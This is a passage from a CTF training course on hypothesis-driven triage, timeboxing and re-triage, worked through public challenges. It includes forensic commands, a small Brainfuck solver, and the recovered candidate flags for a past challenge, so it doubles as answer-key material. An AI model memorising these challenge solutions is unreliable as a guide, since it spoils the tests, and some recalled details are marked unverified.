> **Your steps:** (1) Which hypothesis does `horizontal=13.7` versus `baseline=70.6` kill? (2) What does the repeating gap of 5 kill, and what does it support? (3) What do you still *not* know, and what would you label it?

> [!check]- Answer & Why
>
> 1. **H1 dies.** A global pixel shuffle would leave left-right neighbours as unrelated as the baseline (70.6). They are far more alike (13.7), so pixel order inside a row is mostly preserved.
> 2. **H2 dies and H3 is supported.** If whole rows were intact, the difference at each x → x+1 would be flat across the row. Instead it spikes at x = 4, 9, 14 ... with every gap exactly 5, and 69 spikes means 70 pieces per row. Pieces are 5 pixels wide. A second experiment agrees: reordering whole rows by nearest-neighbour matching only got the mismatch down to about 53 per channel value (vs ≈71 for a random order), which is not a coherent picture.
> 3. The vertical difference (71.2) equals the baseline, so pieces were also moved up and down. That they are 5×1 slivers is **[Inference]**; whether a full reassembly is practical was **[Unverified]** here, since this unit stops at structure. One cheap script separated three structural guesses, and the "failed" row reordering is exactly what the spike pattern predicted.

---

### Boundary Conditions & Failure Modes

| Failure | What it looks like | What to do |
| --- | --- | --- |
| **Overloaded script** | A 200-line "everything" script whose output you cannot map to hypotheses | Keep each printed line tied to one row of the outcome table; if a line serves no hypothesis, delete it |
| **Overlap with no distinct outcomes** | Two hypotheses predict the *same* value for a measurement | That measurement discriminates nothing between them; add a second measurement on which they differ |
| **Expensive component** | One measurement (OCR, brute force) dominates the cost | Split it out and run the cheap lines first; cost-vs-elimination still applies |
| **All rows survive, or none fit** | Every hypothesis is still alive, or the output matches no row | Stop and rebuild the hypothesis list from the five dimensions |
| **Confirmation bias** | You only wrote measurements the favoured guess would pass | Add at least one line whose result would *embarrass* your favourite |

**Defensive reading.** The same compound view helps defenders: a design whose cost lives in a slow key-derivation setting (here, scrypt at 1.44 s per guess) makes brute force impractical without hiding anything. Decoy structure (150 fake edges) adds work for the solver but no security, because the real constraint is the dictionary.

**Timebox and stop condition (whole procedure).** About 20 minutes for a novice. Stop and rebuild the hypothesis list if the outcome table has no surviving row or no killed row.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted problem  
> For "roundabout", suppose the author had **not** shipped `enc.py` and **not** shipped `amontillado.txt`. You only have `secret.txt` and `hint.txt`. Which of A, B, C can you still test in one run, which is lost, and what would you use in place of the story to prune a path search?

> [!check]- Answer & Why  
> A (header and timing) and B (graph shape) need only `secret.txt` and `hint.txt`, so they still run in one script. C (file-order letters spell words) needs *some* word list; use a general English dictionary (for example `/usr/share/dict/words` if installed) as a stand-in, and label it as a substitute because the real list is unknown. D is lost entirely, since there is no story to inspect. The path search would also lose its tight 797-word pruning, so expect it to be slower [Inference]. The lesson: a compound test degrades gracefully, because each measurement depends on specific files, and you can still run the rest.

> [!question] Transfer case  
> `ctfs/TJCTF/2024/misc/trip/` has one file, `IMG_1876.jpeg`, plus a README: "instead of coding tjctf i went on vacay where wss I flag is tjctf{place-name} no spaces, lowercase, and one word". Your hypotheses: **P** data appended after the image, **Q** a second embedded image, **R** location stored in metadata, **S** the answer is in the visible picture. Design one run. Then read this real output and say what it settles:
>
> 
>
```text
size 1094825, last FFD9 (JPEG end marker) at 1094823, trailing bytes: 0
SOI count FFD8FF: 1
EXIF: Make Apple, Model iPhone 11, Software 16.6.1, DateTime 2024:05:08 11:32:12 ...
GPS ifd: {}
```

> [!check]- Answer & Why  
> One script that (a) finds the last JPEG end marker and counts bytes after it, (b) counts JPEG start markers, and (c) dumps EXIF including the GPS block, speaks to P, Q and R in one go. The observed output kills P (0 trailing bytes), Q (only one start marker) and R (the GPS block is empty; EXIF lists only camera facts). It confirms **nothing**, and that is the point: it leaves S, so the remaining work is in the visible picture (the README asks for a place name). This answers the misconception that a test that does not confirm the true hypothesis was wasted: it removed three guesses in one run. [Unverified] what the place is; this unit does not solve it.

---

### Retention Anchors

**Decision triggers**

- You have two or more guesses and each seems to need its own test → look for one measurement all of them touch, and build the compound test.
- An artifact has a recognizable header (`age-encryption.org/v1`, JPEG markers) → read it before anything else; it often kills several guesses for free.
- A test dies on every hypothesis → stop and rebuild the list from the five dimensions.

**Invariants**

- Every printed line must map to at least one row of an outcome table, and different outcomes must mean different things to different hypotheses.
- A good test is measured by guesses eliminated, not by guesses confirmed.
- Write the table **before** running the script, so you cannot reinterpret the output afterwards.

**Common error traps**

- "One hypothesis, one test": wastes time because artifacts are rich enough to answer several questions in the same pass.
- "No confirmation means no progress": three killed guesses are three fewer places to look.
- Letting one expensive measurement hide the cheap ones: run the cheap lines first and the costly one last.

**Spiral link (ch05.it01).** Elimination count and cheapest-first ordering still apply, now to the *bundle*: score a compound test by total hypotheses eliminated per minute of writing plus running time.

**Next (ch05.it03).** Timeboxing and the Two-Dead-End Rule in Cheapest Discriminating Experiments.

## Timeboxing and the Two-Dead-End Rule

## Timeboxing and the Two-Dead-End Rule

### Advance Organizer

**Goal.** You have a ranked list of hypotheses for a challenge with no category label. This unit teaches you to fix a time budget for each hypothesis before you start, and to commit in advance to what happens after two failures: you stop and rebuild the whole list, not just move to the next line.

**Refresher (ch05.it02).** You already know how to design one experiment whose possible outcomes eliminate several hypotheses at once. This unit governs what happens when experiments keep coming back negative.

**Spiral link (ch05.it01).** There you ranked hypotheses by elimination power per unit cost. That ranking was made at one moment, before the evidence arrived. This unit asks what to do when the evidence disagrees with it.

**New terms.**

- **Timebox:** a number of minutes you write down *before* running an experiment. When it expires you must stop and record a verdict.
- **Dead end:** a hypothesis you stop pursuing, in one of two ways. Either it is *killed* (the experiment ran correctly and the signal was absent), or it is *parked* (the box expired without a decisive answer). Both count as one dead end. This is the default used throughout the unit.
- **Re-triage trigger:** the pre-committed event that forces a full rebuild of the hypothesis list. Here it is the second dead end.

**Lab-log convention.** The commands below use `debian:12`. Pin versions in your own log with the `dpkg-query` line in the setup block. This unit does not print tool output it did not observe, so each command carries a *decision rule* (what observation keeps or kills the hypothesis) instead of a transcript. Write your actual output next to each rule. Details recalled from public write-ups are marked `[Unverified]`; confirm them against the public archive entry.

**Procedure card (novice timeboxes).**

| Step | Action | Budget |
| --- | --- | --- |
| 1 | For each hypothesis, write the experiment, an estimated cost, a kill condition, and a box: $\text{box} = \max(5,\ 3 \times \text{cost})$ minutes, capped at 30. The 3× factor is a rule of thumb for novice underestimation `[Inference]`. | 5 min |
| 2 | Start a timer and run the top item. | its box |
| 3 | At the decisive result or box expiry, write one evidence line: "killed because…" or "parked because… (not confirmed)". | 1 min |
| 4 | After dead end 1, spend 30 seconds checking whether the new evidence changes the ranking, then continue. | 0.5 min |
| 5 | **Stop and re-triage if** dead ends reach 2. Rebuild the whole set (see below). The count restarts at zero for the new set. | 10 min |

A box may be renewed once, for half its length, but only if you can state a *new observation* that raises the hypothesis's odds. A new feeling does not count.

```mermaid
flowchart TD
    A["Ranked hypothesis list"] --> B["Take top item. Write box in minutes BEFORE starting"]
    B --> C["Run its cheapest discriminating experiment"]
    C --> D{"Decisive result inside box?"}
    D -- "Confirms" --> E["Resolve: extract, verify"]
    D -- "Kills it" --> F["Dead end +1. Write evidence line"]
    D -- "Box expired" --> F
    F --> G{"Dead ends = 2?"}
    G -- "No" --> H["30-second glance: did evidence change ranking?"]
    H --> B
    G -- "Yes" --> I["RE-TRIAGE: rebuild WHOLE set from evidence and residuals"]
    I --> A
```

### Entry Prediction

> [!question] Entry Prediction  
> You receive one file, `dolls.jpg`, with no category label. Triage gives this ranked list: (1) text hidden in metadata or readable strings, (2) data hidden inside the image by a steganography tool (software that conceals data in an innocent-looking file), (3) faint shapes visible only after adjusting contrast. Test #1 finds nothing. You spend 20 minutes on #2, find nothing, and feel "it must be close". It is now #3's turn.
>
> Predict how the next 40 minutes are most likely wasted, and what you should do at minute 25 instead.

> [!check]- Answer & Why  
> **Prediction:** you work through #3 and then start inventing #4-style variants of stego, because "everything else on the list is dead."
>
> **Why:** the list was built before any evidence existed, so its order is a guess, not a proof chain. Two failures are new evidence, and they say something about the list itself: both hypotheses assumed the answer lives *inside the image data*. Treating the list as exhaustive is the trap. The 20 minutes on #2 is the second trap: "feels close" is a sensation, not an observation.
>
> **Instead:** at the box limit, stop and re-triage the whole set. Sweep the dimensions again (representation, encoding, state, timing, semantics) and ask which facts about the file you never examined.

### Conceptual Why + Worked Example

**Why the rule works.** Each hypothesis has a prior, your belief before testing. The ranking encodes those priors, and a failed experiment changes them. Moving mechanically to the next line ignores that update. Two dead ends is the threshold because one failure is ordinary (your top guess was wrong), while two suggest the whole list shares a hidden assumption. The box exists because a promising-feeling hypothesis can absorb unlimited time without ever producing a decisive result.

**Artifact:** `dolls.jpg`, picoCTF 2019 "Matryoshka doll" (retired, public in picoGym). `[Unverified: year and category recalled from memory; confirm in the archive.]` For this exercise, hide the category tag. The category-less framing is what makes the dimension sweep necessary.

**Setup (Debian 12, `debian:12`).**

```bash
docker run --rm -it -v "$PWD":/w -w /w debian:12 bash
apt-get update && apt-get install -y file unzip binutils xxd libimage-exiftool-perl steghide
dpkg-query -W -f='${Package} ${Version}\n' file unzip binutils xxd libimage-exiftool-perl steghide
```

Record the `dpkg-query` output in your log; it is your version pin. All packages are free. Nothing here needs hardware or a licence.

**Step 1: Triage (10-minute budget).**

```bash
file dolls.jpg
ls -l dolls.jpg
exiftool dolls.jpg
strings -n 8 dolls.jpg | head -n 40
```

Decision: you have a static file, so the **state** and **timing** dimensions are rejected immediately (no process to reset or time). That leaves three dimensions:

| # | Hypothesis | Dimension | Experiment | Cost | Box | Kill condition |
| --- | --- | --- | --- | --- | --- | --- |
| H1 | Plain text in metadata or strings | representation | the `exiftool` and `strings` output above | 2 min | 5 min | no field or line beyond tool boilerplate |
| H2 | Data hidden in the image data with a stego tool | encoding | `steghide extract -sf dolls.jpg -p ""` | 5 min | 15 min | extraction succeeds, or box expires |
| H3 | Faint shapes in the picture | semantics | channel and contrast inspection in an image viewer | 10 min | 30 min, capped at 30 | nothing found after systematic channel passes |

Rejected for H2: `zsteg`, which handles PNG and BMP rather than JPEG, so it fails on format grounds. `stegseek` wordlist cracking is also rejected, because it has no natural stopping point and invites an open-ended time sink.

**Step 2: Dead end 1 (H1).** *Decision rule:* look in EXIF fields such as Comment, Artist and Description for anything that is not camera or software boilerplate. If none, record "H1 killed: no non-boilerplate fields". Public write-ups recall nothing useful here `[Unverified]`, so confirm with your own output.

**Step 3: Dead end 2 (H2).** The empty-passphrase `steghide` run has a built-in weakness. As I recall, its failure message is the same whether there is no payload or the passphrase was wrong `[Unverified: wording]`, so a failure cannot *kill* H2, only *park* it. Log it as "H2 parked at box expiry: negative result ambiguous". **Dead ends = 2. Stop.** Do *not* open H3.

**Step 4: Re-triage (10 minutes).**

1. **List what both dead ends assumed:** the payload lives inside the image data.
2. **Name what you never examined:** the file's true structure beyond its first bytes. Your `strings … | head` only showed the beginning.
3. **Sweep the representation dimension for a file-within-a-file:** extra bytes after the image's end marker (a JPEG declares where the image stops; a reader ignores whatever follows).
4. **Add at least one hypothesis not on the old list.** If you only reshuffled, you have not re-triaged. New list: **H4**, a container appended after the image.

**Step 5: Cheapest discriminating experiment for H4.**

```bash
unzip -l dolls.jpg
```

Why `unzip`: ZIP readers locate the archive's table of contents (the *central directory*) at the **end** of the file, so a JPEG with a ZIP appended still lists. *Decision rule:* a member listing confirms H4. Unzip may warn about extra bytes at the start (exact wording `[Unverified]`), but listing members is the signal. "End-of-central-directory signature not found" kills H4 in one command. Rejected: `binwalk`, which is heavier and prone to false-positive signatures in compressed image data. `unzip` does a strict parse.

**Step 6: Resolve.** Extract with `unzip -o dolls.jpg -d L1`, then run `find L1 -type f`. Triage each extracted file as a *new* artifact. Per public write-ups, the extracted images repeat the same structure for several layers before a text file appears `[Unverified: layer count and filenames]`. Repeat `unzip -l` until it fails; that failure is your stopping condition. Writing a loop for ≤5 layers is a Tier-3 job (30-minute box) and is not worth it `[Inference]`.

**The wrong hypothesis (H2) and its lesson.** H2 was never directly killed. It stopped mattering when H4 accounted for the file. **Misconception corrected:** "H1 and H3 or H2 dead, so the remaining one is right." The truth was not on the list at all.

### Faded Example

**Artifact:** `tftp.pcapng`, picoCTF 2021 "Trivial Flag Transfer Protocol" (retired, public in picoGym) `[Unverified: year recalled]`. A pcap is a recorded network capture.

```bash
DEBIAN_FRONTEND=noninteractive apt-get install -y tshark
tshark -r tftp.pcapng -q -z io,phs
tshark -r tftp.pcapng --export-objects tftp,out
```

| # | Hypothesis | Experiment | Cost | Box |
| --- | --- | --- | --- | --- |
| H1 | Flag-shaped text is visible in the raw bytes | `strings` on the capture | 1 min | 5 min |
| H2 | An HTTP or TLS session holds the flag | first look at which protocols appear | 3 min | 9 min |
| H3 | Payload bytes need decoding (base64 or XOR) | script a decoder | 10 min | **(a) ___** |

Suppose H1 and H2 both die inside their boxes.

> [!question] Faded Example  
> (a) Fill H3's box using the formula.  
> (b) State the residual fact the dead ends leave unexplained.  
> (c) Name the single cheapest experiment from the commands above and the decision rule it gives.  
> (d) What do you do with each file the experiment yields?

> [!check]- Answer & Why  
> **(a)** $\max(5, 3 \times 10) = 30$ minutes, which is already at the cap. But the rule says you should not reach H3 at all, because dead ends = 2.
>
> **(b)** Something *was* transmitted, since the capture is not empty, yet no flag-shaped text and no web session appeared. The dead ends assumed the flag is visible content rather than a transferred *object*.
>
> **(c)** `tshark -r tftp.pcapng -q -z io,phs` prints the protocol hierarchy in one command. If a file-transfer protocol appears, that confirms H4 ("files were transferred; reassemble them"). If the capture holds only protocols you already ruled out, the new hypothesis is dead too and the new list needs another sweep.
>
> **(d)** Treat each exported file as a new artifact with its own triage. Do not guess contents. Public write-ups recall a rotation cipher and a stego step `[Unverified]`; verify against your own output. This is the same move as Matryoshka: new structure, same procedure.

### Boundary Conditions & Failure Modes

- **No list exists.** The rule needs a hypothesis set. With one idea, run the artifact triage checklist first.
- **Re-triage that only reshuffles.** If your rebuilt list contains no hypothesis you did not hold before, the 10 minutes were wasted. Go back to the residual facts and sweep the dimensions again.
- **Unconfirmable negatives.** Passphrase-protected or probabilistic tests (like the `steghide` run) can only *park*. Log them honestly and do not claim a kill.
- **Interactive or rate-limited targets.** A box in minutes is wrong when each attempt changes state or burns a limited allowance. Box in *attempts* instead, set before you start.
- **Box renewal creep.** Renewing more than once, or without a named observation, restores the problem the box was meant to solve.
- **Parked ≠ killed.** A parked hypothesis can return in re-triage with a new experiment. Do not delete it.

### Exit Check (Unassisted Problem & Transfer)

> [!question] Exit Check  
> **Part A (unassisted).** A constructed scenario (no archive entry; decision practice only): a remote service prints a prompt, accepts one line, and answers either "Illegal" or a number. Your list: (H1) it is a restricted Python `eval` jail, box 15 min; (H2) it applies a hidden numeric transform to your input, box 10 min; (H3) its response time depends on the input. You spent 25 minutes on jail-bypass tricks (H1). Then you spent 10 minutes on H2 and got no pattern. Decide your next move and what the new list must contain.
>
> **Part B (transfer).** At minute 14 of H1's 15-minute box, a teammate says "give it ten more, I have a good feeling." What do you ask, and what are the allowed outcomes?

> [!check]- Answer & Why  
> **Part A.** H1 overran its box by 10 minutes, which is a process failure to log. Count it as dead end 1 (parked). H2's expiry is dead end 2. **Stop and re-triage.** Do not move to H3 by default. First review the evidence: the "Illegal" responses are themselves data about *which inputs are rejected*. Per the boundary-probe-before-bypass discipline from CTF06, you skipped mapping that boundary before attempting bypasses. The new list must include at least one hypothesis not previously held, for example: the service filters on character set, so classify rejected inputs first (a minimal-pair probing design); or the answers are stateful. H3 may stay, but only because it is cheap, not because it is next.
>
> **Part B.** Ask: "What new observation, not a feeling, raises H1's odds?" If your teammate can name one, for example an input that changed the response class in a way the jail hypothesis predicts, allow one renewal of half the box (7.5 minutes). If not, the box expires on schedule and you log a verdict. Feelings fail because they cannot distinguish a near miss from a dead end, and that is exactly what boxes are for.

### Retention Anchors

**Decision triggers**

- Before any experiment: write the box. After any box: write the verdict (killed or parked).
- Two dead ends: stop, and rebuild the *whole* set, not the next line.
- Box renewal only with a named new observation, once, at half length.

**Invariants**

- A ranked list is a set of guesses made before evidence; it is not exhaustive and not a chain.
- A re-triage that produces no new hypothesis has not happened.
- Every extracted artifact is a new triage, not a continuation of the old one.

**Common error traps**

- "Everything above it failed, so the next one must be right" (treating the list as exhaustive).
- "Feels close" as a reason to exceed the box.
- Logging a parked, ambiguous negative as a kill.
- Triage that never checks the *end* of the file or the *true* format.

**Next:** ch05.it04 walks one full cold-artifact-to-resolution case under these rules.

## Worked Full Cycle: Cold Artifact to Resolution in Two Dead Ends or Fewer

## Worked Full Cycle: Cold Artifact to Resolution in Two Dead Ends or Fewer

### Advance Organizer

**Goal.** You are handed a file that fits no category. In one sitting you will (1) list structural hypotheses, (2) rank cheap experiments, (3) run them, (4) count dead ends, and (5) re-triage when the count hits two. Then you will resolve the file.

**Refresher on what you already have.**

- **ch05.it03:** a *timebox* caps the time on one hypothesis, and two dead ends on the same lead means stop and re-triage.
- **ch04.it03:** a puzzle that only *looks* like a jail wastes time if you probe it as one.
- **ch03.it03:** non-determinism and hidden state are separate hypotheses.
- **ch02.it04:** an encoding can look like crypto until you test for reversibility without a key.

**Two terms, defined now.**

- **End-to-end hypothesis cycle:** the same loop (generate, rank, test, update) runs from the first minute, not only after a guess fails.
- **Dead-end accounting:** a *dead end* is a lead you committed your timebox to that an observation then killed. An experiment that eliminates hypotheses you were not leading with is not a dead end. That is what an experiment is for.

**The artifact.** Affinity CTF 2019 Quals, task *F-word* (Misc, 200 pts, [ctftime task 9168](https://ctftime.org/task/9168)). The archived writeup is [ctftime writeup 16403](https://ctftime.org/writeup/16403) by zonemix / kernelpoppers. It links the original by BaileyBelisario. The event is over.

**Environment (stated honestly).** Every command below was run on **Ubuntu 24.04.5 LTS** (Debian family) with GNU coreutils 9.4, `file` 5.45 and Python 3.12.3 (stdlib only). I did *not* run on Kali. [Unverified on Kali; these are stock tools.] The writeup used the online copy.sh encoder and emulator. The free offline equivalent is the 50-line `bfk.py` below, which I wrote and ran.

**Realistic timebox for a novice:** 60 minutes total, at most 10 minutes per hypothesis. **Stop and re-triage if** you have spent 2 dead ends, any one experiment passes 10 minutes, or the census contradicts every row of your hypothesis table.

> [!question] Entry Prediction  
> The artifact is 360 characters drawn from `^ ! - ? A & *` and nothing else. The first line looks like `^^^^!^^^^-A?--&-----&&^^^&^!^^^-A?^&!^^^^^-A?`. You suspect "some esoteric language with swapped symbols," so you map symbols one-for-one onto Brainfuck's eight (`+ - > < . , [ ]`) and run the result. Predict what happens, and name one fact in the census that should have warned you.
>
> > [!check]- Answer & Why  
> > It fails. The census has 6 body symbols plus one rare `*`. A program that prints text needs at least 7 distinct Brainfuck operations (`+ - > < . [ ]`; `,` is input and is not needed for output). Six symbols cannot cover seven operations, so one operation is merged into another or absent. A one-for-one swap cannot be complete, which is the pigeonhole principle applied to the alphabet. You still run the swap because it takes 2 minutes. The *place* it fails names which operation is missing.

---

### Conceptual Why + Worked Example

**Why the cycle works.** A "category-less" challenge is not a mystery. It varies along a few *dimensions*, and each dimension leaves a cheap, checkable signal in the artifact.

| Dimension | Hypothesis for this artifact | If true, you would see | Cost |
| --- | --- | --- | --- |
| Encoding / crypto confusion | **H1** substitution cipher onto English text | 20+ distinct symbols, letter-like frequency skew | 1 min |
| Encoding | **H2** positional numeral (base-6/7 digits) | roughly even symbol use, no glued pairs | 1 min |
| Representation | **H3** swapped-token esolang (Brainfuck family) | tiny alphabet, opener/closer pairs, a rare terminator | 1 min |
| State / timing | **H4** live service with hidden state | a host, a port, a prompt | 0 min |
| Semantics (layout) | **H5** a picture or 2-D reading | some wrap width where rows align | 1 min |

You rank these hypotheses by the *elimination count* of the cheapest experiment that tests them. This is informal information gain: how many rows a single outcome removes.

**H4 costs nothing.** `file` reports `ASCII text`. The task offers no host or port, and nothing in it can be interacted with. Per **boundary-probe-before-bypass**, a jail or service hypothesis with zero triggering signals gets *parked*, not tested.

**The cycle as a diagram.**

```mermaid
flowchart TD
  A["Cold artifact"] --> B["Triage: file, size, charset census"]
  B --> C["Generate hypotheses across dimensions"]
  C --> D["Rank by elimination per minute"]
  D --> E["Run cheapest compound experiment"]
  E --> F{"Lead killed?"}
  F -- "no, lead survives" --> G["Refine lead, next experiment"]
  F -- "yes" --> H["Dead-end ledger +1"]
  H --> I{"Ledger = 2?"}
  I -- "no" --> D
  I -- "yes" --> J["Re-triage: change the experiment TYPE"]
  J --> D
  G --> K{"Output checks out?"}
  K -- "no" --> D
  K -- "yes" --> L["Close the ledger: record what bought information"]
```

#### Step 0: Reproduce the artifact with a checksum

The challenge text is the 8-line block in writeup 16403. It wraps at 45 columns, so newlines are display artifacts, not data. Paste it into `artifact.txt`, then check you copied it faithfully:

```bash
# Ubuntu 24.04.5, coreutils 9.4
tr -d '\n' < artifact.txt | sha256sum
# observed: e52fc37d4d2ee688f021c135ca50e590e869396171b57c506829242bef30b9dc  -
```

#### Step 1: Compound experiment E1 (census plus structure)

```bash
# Ubuntu 24.04.5, file 5.45, coreutils 9.4
file artifact.txt
tr -d '\n' < artifact.txt | fold -w1 | sort | uniq -c | sort -rn | awk '{printf "%s:%s  ",$2,$1} END{print ""}'
tr -d '\n' < artifact.txt | grep -o 'A?' | wc -l
tr -d '\n' < artifact.txt | grep -oP 'A(?!\?)' | wc -l
```

```text
artifact.txt: ASCII text
^:141  -:110  &:36  A:24  ?:24  !:24  *:1
24
0
```

**Reading it.**

- `!`, `A` and `?` each occur exactly 24 times.
- `A` is *always* glued to `?`, in 24 of 24 cases.
- `*` occurs once.
- `&` occurs 36 times.

**Verdicts.**

- **H1 is dead:** seven symbols cannot spell a mixed-case, punctuated flag.
- **H2 is dead:** a numeral does not glue symbols into fixed bigrams.
- **H3 is the lead.** It predicts paired loop delimiters (24 `!` against 24 `A?`), and the glued bigram looks like a closing bracket plus a pointer move.
- **A free prediction:** if `&` means "print," the output is 36 characters long.

**None of that cost a dead end.** E1 killed hypotheses I was not leading with.

---

### Faded Example

Mind Boggle (BuckeyeCTF 2025, [writeup 40485](https://ctftime.org/writeup/40485)) gives you a second real artifact to run the same cycle on. The writeup says the file `mystery.txt` contains a long string of symbols that begins `-[----->+<]>++.--.`. Its distinct characters are exactly the eight Brainfuck characters. Running it in an online interpreter outputs a long hexadecimal string, and decoding that as hex gives a Base64 string. Base64 decoding reveals the flag.

Fill in the blanks before you open the answer:

| Step | Your entry |
| --- | --- |
| Alphabet census says | ________ |
| Cheapest experiment | ________ |
| Dead ends consumed | ________ |
| Output charset after layer 1 | ________ |
| Which dimension does layer 2→3 belong to? | ________ |

> [!question] Fill the table  
> Complete the five rows, then write one sentence on why this artifact needed *no* symbol swap, unlike F-word.
>
> > [!check]- Answer & Why
> >
> > - **Census:** 8 symbols, exactly Brainfuck's alphabet, so the alphabet *is* the language and this is the syntax-as-fingerprint case.
> > - **Cheapest experiment:** paste it into an existing interpreter (interpreter-substitution). Writing a solver would cost far more for the same information.
> > - **Dead ends:** 0.
> > - **Output charset:** hex digits (0-9, a-f), a restricted-alphabet fingerprint of an encoding layer.
> > - **Dimension:** encoding, a nested-encoding chain (hex, then Base64).
> >
> > **Sentence:** F-word *lost* an operation (`>`) and merged another (`]>`), so no off-the-shelf interpreter fits. Mind Boggle changed nothing, so an interpreter works at once. The same cycle gave different dead-end counts because the artifacts differ.

---

### Boundary Conditions & Failure Modes

The cycle reduces wasted time. It does not guarantee a solution.

- **Census on a binary blob.** E1 assumes text. For binary, start from a magic-byte or signature check and byte-level differential comparison instead.
- **Too few distinguishing signals.** If every hypothesis predicts the same census, E1 eliminates nothing. Say so, and move to a compound test with overlapping signals.
- **Known-plaintext baselines need the plaintext.** The prefix trick below works only because CTF flags usually have a fixed prefix.
- **The tool lied.** My interpreter fails on a negative pointer. Some online interpreters wrap the tape and print garbage instead. Same bug, different symptom, so read the *location* of a failure, not just its wording.
- **A flag-shaped string is not a verified flag.** The next section shows eight placements that all print plausible text.

**The wrong hypothesis killed in this unit.** DE1 and DE2 below are the *failed path*. The lead "this is Brainfuck with a character swap, so `tr` and run" was wrong. It was not wrong about the language. It was wrong about completeness.

**Misconception corrected.** The cycle is not a fallback for when your first guess fails. Your first guess is simply row 1 of the table, and writing the table takes 5 minutes.

---

### Worked Example, Continued: Two Dead Ends and a Re-triage

#### Dead end 1: one-for-one swap, then run

I rejected "just paste it in an online interpreter" because the symbols are not Brainfuck's. The `tr` mapping below follows the writeup: `^`→`-`, `!`→`[`, `-`→`+`, `?`→`]`, `A`→`<`, `&`→`.`.

```bash
# Ubuntu 24.04.5, Python 3.12.3 (stdlib only); bfk.py is listed in the next section
tr -d '\n*' < artifact.txt | tr '\^!\-?A&' '\-[+]<.' > de1.bf
python3 bfk.py run de1.bf
```

```text
FAIL: pointer left the tape at pc=10
```

Instruction 10 is the first `<`. Brainfuck is a tape of numbered cells with a pointer. `<` moves left. There is no `>` anywhere, so the pointer has nowhere to be but cell 0, and `<` falls off the tape. **Dead ends: 1.** The failure location names the missing operation.

#### Dead end 2: add `>` after every `]`

The writeup notes that `?` stands for `]>`, the idiom generators emit for a multiplication loop. That means `>` follows every closing bracket.

```bash
sed 's/\]/]>/g' de1.bf > de2.bf
python3 bfk.py run de2.bf
```

```text
FAIL: pointer left the tape at pc=10
```

The failure did not move, because pc=10 comes before any `]`. **Zero information gained** is the signal that this experiment type is exhausted. The `]>` patch is true, as the baseline will show, but it is not sufficient: 24 loops each contain a `<` with no `>` inside them. **Dead ends: 2. Re-triage trigger fires** (re-triage count: 1 of a maximum of 2).

#### Re-triage: change the experiment *type*

The lead H3 is still alive. The census still supports it. What is exhausted is *guess-patch-run*. The experiment-ranking table below shows what to try next.

| Experiment | Cost | Eliminates | Verdict |
| --- | --- | --- | --- |
| E3 swap and run | 2 min | tests lead only, one bit | done, spent |
| Guess more patches | 5-10 min each | one placement per try | rejected: 36 slots, no feedback |
| **E4 known-plaintext baseline** | ~10 min | all three `>` placement classes at once | **chosen** |

---

### Resolution

#### E4: baseline construction (a differential comparison)

CTF flags start with a known prefix. This event's writeup types the prefix `AFFCTF{` into a Brainfuck text generator, copy.sh's online encoder. I had no network on the lab machine. So the baseline line is quoted from writeup 16403 (it begins `----[---->+<]>++.` and is one line). Paste it into `prefix.bf` and check it:

```bash
# Ubuntu 24.04.5, coreutils 9.4 / Python 3.12.3
printf '%s' '<paste the one baseline line from writeup 16403>' | sha256sum
# observed: a0d0f75bb2090ceba9c0f7ecf2636d5ec86403f92975efd93429b75de614648c  -
python3 bfk.py run prefix.bf
tr -d '>' < prefix.bf | tr '\-+[]<.' '\^\-!?A&' > base_fwd.txt
tr -d '\n' < artifact.txt > art_flat.txt
wc -c < base_fwd.txt
cmp -n "$(wc -c < base_fwd.txt)" base_fwd.txt art_flat.txt && echo PREFIX_MATCH
```

```text
b'AFFCTF{'
61
PREFIX_MATCH
```

**What it proves.** The artifact is a *pure function* of real Brainfuck. The map is: delete every `>`, then substitute six symbols. The first 61 artifact characters equal the baseline pushed through that map. That is a **reversibility-without-key** result: no secret, only a lossy rewrite.

**What it gives you.** Compare the baseline to the artifact and read off where `>` was dropped:

- **Class 1:** after every `]`.
- **Class 2:** inside each loop, at the single boundary between the `-` run and the `+` run.
- **Class 3:** after a `.` before the next loop. This is not derivable from the baseline.

Classes 1 and 2 give 48 `>` (24 loops × 2). That is rule-derivable, no guessing.

#### The solver (about 50 lines, my own, free equivalent of the online emulator)

```python
# bfk.py: Python 3.12.3 stdlib only
import re, sys
class Fail(Exception): pass
def jumps(p):
    j, st = {}, []
    for i, c in enumerate(p):
        if c == '[': st.append(i)
        elif c == ']': k = st.pop(); j[i] = k; j[k] = i
    return j
def step(p, tape, ptr, limit=20000):            # run p once; return (tape, ptr, printed bytes)
    j, pc, n, out, tape = jumps(p), 0, 0, [], dict(tape)
    while pc < len(p):
        c, v, n = p[pc], tape.get(ptr, 0), n + 1
        if n > limit: raise Fail('step limit at pc=%d' % pc)
        if c == '+': tape[ptr] = (v + 1) % 256
        elif c == '-': tape[ptr] = (v - 1) % 256
        elif c == '>': ptr += 1
        elif c == '<':
            ptr -= 1
            if ptr < 0: raise Fail('pointer left the tape at pc=%d' % pc)
        elif c == '.': out.append(v)
        elif c == '[' and v == 0: pc = j[pc]
        elif c == ']' and v != 0: pc = j[pc]
        pc += 1
    return tape, ptr, out
def rules(s):                                    # baseline-derived rules 1 and 2
    s = s.replace(']', ']>')                     # 1: '>' after every ']'
    def mid(m):                                  # 2: '>' where the loop body switches +/- runs
        b = m[1]; i = next(k for k in range(1, len(b)) if b[k] != b[0])
        return '[' + b[:i] + '>' + b[i:] + '<]'
    return re.sub(r'\[([+-]+)<\]', mid, s)
def search(s):                                   # oracle: every printed byte is printable ASCII
    segs = [x for x in re.split(r'(?<=\.)', rules(s)) if x]
    sols = []
    def dfs(i, tape, ptr, text):
        if i == len(segs): sols.append(text); return
        for pre in ('', '>'):
            try: t, q, o = step(pre + segs[i], tape, ptr)
            except Fail: continue
            if o and 32 <= o[0] <= 126: dfs(i + 1, t, q, text + chr(o[0]))
    dfs(0, {}, 0, '')
    return len(segs), sols
if __name__ == '__main__':
    cmd, src = sys.argv[1], re.sub(r'[^-+<>.\[\]]', '', open(sys.argv[2]).read())
    if cmd == 'run':
        try: print(bytes(step(src, {}, 0)[2]))
        except Fail as e: print('FAIL:', e)
    else:
        n, sols = search(src)
        print('slots:', n, '| surviving placements:', len(sols))
        for t in sorted(set(sols)): print(t)
```

```bash
# Ubuntu 24.04.5, Python 3.12.3; reuses de1.bf from dead end 1
time python3 bfk.py search de1.bf
```

```text
slots: 36 | surviving placements: 8
AFFCTF{J3St_4n0THER_BrainF-w0rd_!!!}
AFFCTF{J3St_4n0theR_BrainF-w0rd_!!!}
AFFCTF{JuSt_4n0THER_BrainF-w0rd_!!!}
AFFCTF{JuSt_4n0theR_BrainF-w0rd_!!!}
real	0m0.105s
```

